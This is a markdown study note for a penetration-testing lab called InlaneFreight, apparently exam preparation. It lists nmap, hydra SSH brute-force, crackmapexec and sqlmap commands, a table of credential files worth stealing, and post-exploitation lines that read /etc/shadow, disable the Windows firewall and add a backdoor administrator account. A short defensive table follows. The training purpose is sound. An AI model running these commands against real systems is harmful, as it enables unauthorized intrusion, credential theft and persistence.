```markdown
---
tags:
  - cpts
  - penetration-testing
  - inlanefreight-penetration-test
date: "2023-11-07"
status: complete
difficulty: intermediate
---

# InlaneFreight Penetration Test Attack Path

> **🎯 Objective:** Document the attack path and findings from the InlaneFreight penetration test.

---

## 📋 Overview

The objective of this penetration test is to document the steps taken during the assessment, including reconnaissance, enumeration, vulnerability identification, exploitation, and post-exploitation activities. This report will serve as a reference for future assessments and training purposes.

**Key Concepts:**
- Reconnaissance
- Enumeration
- Vulnerability Scanning
- Exploitation
- Post-Exploitation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV -oN nmap_initial.txt <TARGET_IP>
```

### Service-Specific Enumeration
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://<TARGET_IP> -f -vV
crackmapexec smb <TARGET_IP> -u users.txt -p passwords.txt --shares
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Outdated software versions | Increased risk of exploitation | High |
| Weak authentication mechanisms | Easy to bypass security controls | Medium |
| Unencrypted sensitive data | Exposure to unauthorized access | High |
| Misconfigured services | Unauthorized access and privilege escalation | Critical |

### Misconfiguration Checklist
- [ ] Open ports with default credentials
- [ ] Insecure file permissions
- [ ] Missing patches or updates
- [ ] Weak encryption protocols

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SSH Brute Force
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://<TARGET_IP> -f -vV
```

### Attack Vector 2: SMB Enumeration and Lateral Movement
```bash
crackmapexec smb <TARGET_IP> -u users.txt -p passwords.txt --shares
```

### Attack Vector 3: SQL Injection
```bash
sqlmap -u "http://<TARGET_IP>/login.php" --data="username=admin&password=pass" --batch
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
find / -name ".ssh" -type d -exec ls -la {} \;
cat /etc/shadow
```

### Persistence & Lateral Movement
```bash
netsh advfirewall set currentprofile state off
net user hacker Passw0rd! /add
net localgroup administrators hacker /add
```

---

## 🗺️ Exam Mental Model

```text
Penetration Test -> Reconnaissance -> Enumeration -> Vulnerability Scanning -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] Attack Path Rule of Thumb
> Document each step and tool used during the penetration test for future reference.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SSH Brute Force | Intrusion detection systems (IDS) | Strong password policies, account lockout mechanisms |
| SMB Enumeration | Security information and event management (SIEM) | Regular patching, secure configuration |
| SQL Injection | Web application firewalls (WAF) | Input validation, parameterized queries |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Document each phase of the penetration test.
> 2. Use tools like Hydra and CrackMapExec for enumeration and exploitation.
> 3. Secure sensitive data and configurations to prevent unauthorized access.

---

## 🔗 Related Topics

- [[Reconnaissance Techniques]]
- [[Vulnerability Scanning Tools]]
- [[Exploitation Methods]]

---

## 🧪 Practice

- [ ] HTB Room: InlaneFreight
- [ ] CTF Challenge: SQL Injection
- [ ] Reproduce exploit manually without tools
```